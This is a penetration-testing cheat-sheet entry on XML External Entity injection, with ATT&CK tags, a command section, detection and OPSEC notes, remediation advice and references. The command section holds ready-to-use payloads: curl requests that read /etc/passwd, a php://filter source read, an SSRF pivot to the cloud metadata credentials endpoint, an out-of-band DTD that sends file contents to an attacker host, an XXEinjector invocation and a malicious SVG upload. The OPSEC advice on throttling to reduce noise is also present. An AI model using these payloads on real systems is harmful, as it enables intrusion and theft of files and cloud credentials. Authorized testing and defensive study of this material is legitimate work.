---
id: WEB-XXE
title: "XML External Entity (XXE) Injection"
category: web-application
attack: ["T1190", "T1005"]
platforms: ["web", "linux", "windows"]
tags: ["xxe", "xml", "oob", "file-read"]
tools: ["burpsuite", "curl", "xxeinjector"]
risk: high
---
# XML External Entity (XXE) Injection

> **ATT&CK:** T1190, T1005 · **Category:** Web Application (VAPT) · **Platforms:** web, linux, windows · **OPSEC risk:** high

## Overview

XXE occurs when an XML parser processes a document that declares a DOCTYPE with external entities, letting an attacker force the server to read local files, disclose source code, or make server-side requests. It surfaces anywhere XML is accepted: SOAP/REST APIs, SAML, file imports (DOCX/XLSX/SVG), and RSS/sitemap parsers. On engagements its highest impact is local file read (/etc/passwd, config, credentials) and pivoting into SSRF against internal hosts or cloud metadata; blind variants are proven out-of-band.

## Commands

```bash
# Classic in-band read: declare a SYSTEM entity and reflect it in a field the response echoes back.
curl -s -X POST https://<TARGET>/api -H "Content-Type: application/xml" --data-binary $'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>'
# php://filter base64-encodes source so characters that would break XML parsing survive; decode to recover code and secrets.
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">
# Pivot XXE into SSRF to reach the cloud instance metadata service or internal-only hosts.
<!DOCTYPE r [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]>
# Blind/OOB: load an external parameter-entity DTD from your host; pair with the x.dtd payload below.
curl -s -X POST https://<TARGET>/api --data-binary $'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % ext SYSTEM "http://<LHOST>/x.dtd"> %ext;]><r>1</r>'
# Host this as http://<LHOST>/x.dtd; nested parameter entities read a file and exfil it over HTTP (watch your listener / interactsh).
<!ENTITY % file SYSTEM "file:///etc/hostname"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<LHOST>/?d=%file;'>">%eval;%exfil;
# Automates OOB and php-filter exfiltration from a Burp-saved request with the injection point marked XXEINJECT.
ruby XXEinjector.rb --host=<LHOST> --httpport=8888 --file=request.txt --path=/etc/passwd --oob=http --phpfilter
# Upload as an avatar/import file where a server-side SVG/Office XML parser resolves entities.
printf '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>' > x.svg
```

## Detection & OPSEC

XML carrying <!DOCTYPE, <!ENTITY, SYSTEM, php://filter, or file:// is flagged by WAF XML/XXE signatures (and by generic injection rules where deep XML body inspection is enabled) and recorded in application and WAF access logs. Blind/OOB variants force the server to make attacker-controlled DNS and HTTP(S) requests, which are highly visible in egress proxy logs, DNS resolver logs, and interaction servers; a web-tier host suddenly resolving external domains or hitting 169.254.169.254 is anomalous in VPC/NetFlow data. EDR on the app host may observe the XML parser process reading /etc/passwd or config files. In-band reads are quieter but produce abnormally large or oddly structured XML responses. Throttle and target one confirmed parameter to reduce noise.

## Remediation

Disable DTDs and external-entity resolution in every XML parser. Java: enable XMLConstants.FEATURE_SECURE_PROCESSING and set the disallow-doctype-decl feature true, plus external-general-entities and external-parameter-entities false. .NET: set XmlReaderSettings.DtdProcessing=Prohibit and XmlResolver=null. libxml2 >= 2.9 disables entity expansion by default (never re-enable via libxml_disable_entity_loader(false)). Python: use defusedxml. Also disable XInclude, keep parsers patched, prefer JSON over XML where feasible, and apply least-privilege/egress controls so a parser cannot reach internal services or the metadata endpoint.

## References

- https://portswigger.net/web-security/xxe
- https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html
- https://attack.mitre.org/techniques/T1190/

